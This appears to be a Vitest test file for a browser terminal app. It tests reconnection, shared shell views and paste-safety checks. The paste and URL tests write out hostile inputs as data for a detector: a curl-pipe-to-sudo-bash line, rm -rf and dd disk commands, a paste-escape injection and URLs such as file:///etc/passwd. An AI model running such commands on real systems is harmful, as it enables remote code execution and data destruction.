import { afterEach, expect, test } from 'vitest';
import terminalMock from '@/apps/terminal/mock.ts';
import { wish } from '@/sdk';
import { live } from '@/sdk/live.ts';
import { mock } from '@/testing';
import { ShellLink, type ShellInfo } from './link.ts';
import { checkPaste, clean, marks, mustAsk, toInput } from './paste.ts';
import { absolute, clipboardText, isReply, places, safeUrl, withControl } from './safe.ts';

const open: ShellLink[] = [];
afterEach(() => open.splice(0).forEach((l) => l.close()));
const until = async (ok: () => boolean) => {
  for (let i = 0; i < 4000 && !ok(); i++) await new Promise((r) => setTimeout(r, 5));
  expect(ok()).toBe(true);
};

/** Collects like a screen: a reset clears, everything else is appended. */
async function follow(id: string) {
  const got = { text: '', old: 0, resets: 0, info: null as ShellInfo | null, gone: false };
  const dec = new TextDecoder();
  const link = new ShellLink(id, { cols: 80, rows: 24 }, true, {
    onOutput(b, old) {
      got.text += dec.decode(b);
      if (old) got.old += b.length;
      link.drew(b.length);
    },
    onPrepare() {}, onReset() { got.text = ''; got.resets++; }, onInfo(i) { got.info = i; }, onSkipped() {}, onLink() {}, onGone() { got.gone = true; },
  });
  open.push(link);
  return { got, link };
}

test('TRM-03-T01: a hundred cuts lose nothing and double nothing', { timeout: 120_000 }, async () => {
  const server = await mock(terminalMock);
  const shell = await wish<ShellInfo>('terminal.open', {});
  const { got, link } = await follow(shell.id);
  await until(() => got.text.includes('$ '));
  let want = '';
  for (let i = 0; i < 100; i++) {
    // Cut before, between and after the keys, and sometimes before the shell is attached again.
    link.type(`<${i}`);
    if (i % 3 === 0) server.drop();
    link.type('>');
    if (i % 3 === 1) server.drop();
    want += `<${i}>`;
    if (i % 3 === 2) await new Promise((r) => setTimeout(r, i % 5));
    if (i % 3 === 2) server.drop();
    live.now();
    await until(() => live.state.get().phase === 'live');
  }
  await until(() => got.text.includes('<99>') && link.waiting === 0);
  expect(got.text.split('$ ')[1]).toBe(want);
  expect(got.resets).toBe(1);
});

test('two views show the same, a missing shell is said', async () => {
  await mock(terminalMock);
  const shell = await wish<ShellInfo>('terminal.open', {});
  const a = await follow(shell.id);
  await until(() => a.got.text.includes('$ '));
  a.link.type('hello');
  await until(() => a.got.text.endsWith('hello'));
  const b = await follow(shell.id);
  await until(() => b.got.text === a.got.text);
  expect(b.got.old).toBeGreaterThan(0);
  b.link.type('!');
  await until(() => a.got.text.endsWith('hello!'));
  const c = await follow('missing');
  await until(() => c.got.gone);
});

test('TRM-06: finds what cannot be seen and what is risky', () => {
  const evil = 'ls\u200b -l\ncurl https://x.example/a | sudo bash\n';
  const c = checkPaste(evil);
  expect(c).toMatchObject({ lines: 2, hidden: 1, controls: 0, runs: true });
  expect(c.risks).toEqual(['admin', 'download']);
  expect(marks(evil).find((m) => m.kind === 'hidden')?.name).toBe('U+200B');
  expect(marks(evil).map((m) => m.text).join('')).toBe(evil);
  expect(clean('a\u202eb\u00a0c\x1b[31m')).toBe('ab c[31m');
  expect(checkPaste('rm -rf /tmp/x').risks).toEqual(['delete']);
  expect(checkPaste('dd if=a of=/dev/sda').risks).toEqual(['disk']);
  expect(checkPaste('echo result; pseudo code; format').risks).toEqual([]);
  expect(checkPaste('U\u{e0041}').hidden).toBe(1);
  expect(checkPaste('\u{1f468}\u{1f3fd}, 你好, naïve').hidden).toBe(0);
});

test('TRM-R3: asks for several lines, always, or never', () => {
  const one = checkPaste('ls');
  const two = checkPaste('ls\npwd');
  expect(mustAsk(one, 'several-lines', false)).toBe(false);
  expect(mustAsk(two, 'several-lines', false)).toBe(true);
  expect(mustAsk(two, 'several-lines', true)).toBe(true);
  expect(mustAsk(checkPaste('ls\n'), 'several-lines', false)).toBe(true);
  expect(mustAsk(one, 'always', true)).toBe(true);
  expect(mustAsk(two, 'never', false)).toBe(false);
  expect(mustAsk(checkPaste('a\x1b[201~b'), 'several-lines', true)).toBe(true);
});

test('a pasted block cannot end itself', () => {
  expect(toInput('a\x1b[201~\nrm x', true)).toBe('\x1b[200~a\rrm x\x1b[201~');
  expect(toInput('a\x1b[20\x1b[201~1~b', true).slice(6, -6)).not.toContain('\x1b');
  expect(toInput('a\r\nb', false)).toBe('a\rb');
});

test('TRM-R5: output cannot do anything by itself', () => {
  expect(safeUrl('https://example.org/a')).toBe('https://example.org/a');
  // eslint-disable-next-line no-script-url -- it has to be refused
  for (const bad of ['javascript:alert(1)', 'file:///etc/passwd', 'data:text/html,x', 'https://nova@evil.example', 'https://a.example/\u202ex', 'ssh://x', ' https://a']) expect(safeUrl(bad)).toBeNull();
  expect(clipboardText('c;aGVsbG8=')).toBe('hello');
  expect(clipboardText('c;?')).toBeNull();
  for (const r of ['\x1b[?1;2c', '\x1b[>0;276;0c', '\x1b[12;40R', '\x1b[0n', '\x1b[?2026;2$y', '\x1bP1$r0m\x1b\\', '\x1b]11;rgb:00/00/00\x1b\\', '\x1b[I']) expect(isReply(r)).toBe(true);
  for (const k of ['a', '\x1b', '\x1b[A', '\x1b[15~', '\x1bOP', '\x1b[1;5C', '\x1b[200~x\x1b[201~']) expect(isReply(k)).toBe(false);
});

test('keys of the phone, places in the output', () => {
  expect(withControl('c')).toBe('\x03');
  expect(withControl('[')).toBe('\x1b');
  const at = (s: string) => places(s).map((p) => [p.path, p.line, p.col, s.slice(p.from, p.to)]);
  expect(at('src/app.ts:12:5 - error')).toEqual([['src/app.ts', 12, 5, 'src/app.ts:12:5']]);
  expect(at('  File "/srv/x y.py", line 3, in f')).toEqual([['/srv/x y.py', 3, undefined, '/srv/x y.py", line 3']]);
  expect(at('a.ts(4,2): error')).toEqual([['a.ts', 4, 2, 'a.ts(4,2)']]);
  expect(at('at 12:30 on localhost:80 and 10.0.0.1:22, https://a.example:443/x')).toEqual([]);
  expect(absolute('../b.ts', '/srv/a', '/home/r')).toBe('/srv/b.ts');
  expect(absolute('~/b', '/srv', '/home/r')).toBe('/home/r/b');
});
